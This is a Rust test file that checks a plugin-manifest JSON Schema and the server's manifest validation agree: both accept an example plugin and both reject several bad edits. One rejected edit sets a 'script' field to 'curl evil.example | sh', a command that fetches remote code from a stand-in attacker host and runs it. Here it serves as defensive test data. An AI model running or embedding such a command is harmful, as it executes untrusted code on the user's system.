//! The manifest JSON Schema and the server's manifest rules agree on the example plugin and
//! on manifests both must refuse.
#![allow(clippy::unwrap_used, clippy::expect_used)]

use rustapex_plugins::Manifest;
use serde_json::{Value, json};

const SCHEMA: &str = include_str!("../../../schema/plugin/v1/plugin.schema.json");
const EXAMPLE: &str = include_str!("../../../examples/plugins/notify/plugin.yaml");

fn validator() -> jsonschema::Validator {
    let schema: Value = serde_json::from_str(SCHEMA).unwrap();
    jsonschema::draft202012::new(&schema).unwrap()
}

fn example() -> Value {
    serde_yaml_ng::from_str(EXAMPLE).unwrap()
}

#[test]
fn the_example_manifest_is_valid_for_both() {
    let doc = example();
    let errors: Vec<String> = validator()
        .iter_errors(&doc)
        .map(|e| e.to_string())
        .collect();
    assert!(errors.is_empty(), "{errors:?}");
    let manifest = Manifest::parse(EXAMPLE).unwrap();
    manifest
        .check(&semver::Version::parse(env!("CARGO_PKG_VERSION")).unwrap())
        .unwrap();
    assert_eq!(manifest.id, "example.notify");
    assert_eq!(manifest.actions.len(), 2);
}

#[test]
fn both_refuse_what_a_manifest_must_not_say() {
    let v = validator();
    for edit in [
        json!({ "type": "wasm" }),
        json!({ "permissions": ["item_values"] }),
        json!({ "permissions": ["outbound_http", "database"] }),
        json!({ "id": "Not An Id" }),
        json!({ "script": "curl evil.example | sh" }),
        json!({ "manifest_version": 2 }),
    ] {
        let mut doc = example();
        for (k, value) in edit.as_object().unwrap() {
            doc[k] = value.clone();
        }
        assert!(!v.is_valid(&doc), "schema accepted {edit}");
        let server = Manifest::from_json(&doc)
            .map_err(|e| vec![e])
            .and_then(|m| m.check(&semver::Version::new(0, 5, 0)));
        assert!(server.is_err(), "server accepted {edit}");
    }
}
